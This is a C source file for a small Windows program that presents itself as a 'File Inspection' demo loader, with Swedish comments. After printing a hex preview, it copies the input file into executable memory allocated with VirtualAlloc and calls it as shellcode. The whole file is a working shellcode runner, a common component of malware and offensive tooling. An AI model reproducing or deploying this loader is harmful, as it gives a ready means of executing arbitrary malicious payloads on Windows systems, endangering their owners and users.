#include <stdio.h>
#include <stdlib.h>
#include <string.h>  // strcmp och memcpy
#include <fcntl.h>
#include <io.h>
#include <windows.h> // VirtualAlloc, VirtualFree och GetLastError

#define MAX_FILE_SIZE (1024U * 1024U)

int main(int argc, char* argv[])
{
    FILE* file = NULL;
    unsigned char* buffer = NULL;
    size_t bytes_read;
    size_t preview_size;
    int use_stdin = 0;
    int read_error;

    if (argc != 2)
    {
        fprintf(stderr, "Usage: demo_loader.exe <input_file|->\n");
        return 1;
    }

    use_stdin = strcmp(argv[1], "-") == 0;

    if (use_stdin)
    {
        if (_setmode(_fileno(stdin), _O_BINARY) == -1)
        {
            fprintf(stderr, "Error: Cannot configure binary input.\n");
            return 1;
        }
        file = stdin;
    }
    else
    {
        if (fopen_s(&file, argv[1], "rb") != 0 || file == NULL)
        {
            fprintf(stderr, "Error: Cannot open input file.\n");
            return 1;
        }
    }

    buffer = malloc(MAX_FILE_SIZE + 1U);

    if (buffer == NULL)
    {
        fprintf(stderr, "Error: Memory allocation failed.\n");
        if (!use_stdin)
            fclose(file);
        return 1;
    }

    bytes_read = fread(buffer, 1, MAX_FILE_SIZE + 1U, file);
    read_error = ferror(file);

    if (!use_stdin)
        fclose(file);

    if (read_error)
    {
        fprintf(stderr, "Error: Failed to read input.\n");
        free(buffer);
        return 1;
    }

    if (bytes_read == 0 || bytes_read > MAX_FILE_SIZE)
    {
        fprintf(stderr, "Error: Invalid or oversized file.\n");
        free(buffer);
        return 1;
    }

    printf("Demo Loader - File Inspection\n");
    printf("Loaded bytes: %zu\n", bytes_read);

    preview_size = bytes_read < 8 ? bytes_read : 8;

    printf("First bytes: ");
    for (size_t i = 0; i < preview_size; i++)
    {
        printf("%02X ", (unsigned int)buffer[i]);
    }
    printf("\n");
    printf("Status: File loaded into memory successfully.\n");

    // --- START PÅ EXEKVERING ---
    printf("Executing payload...\n");

    void* exec_mem = VirtualAlloc(
        NULL,
        bytes_read,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    if (exec_mem == NULL) {
        fprintf(stderr, "Error: VirtualAlloc failed (%lu).\n", GetLastError());
        free(buffer);
        return 1;
    }

    memcpy(exec_mem, buffer, bytes_read);

    // Anropa shellcoden
    ((void(*)())exec_mem)();

    // Städa upp (nås oftast inte om payloaden inte returnerar)
    VirtualFree(exec_mem, 0, MEM_RELEASE);
    free(buffer);
    return 0;
}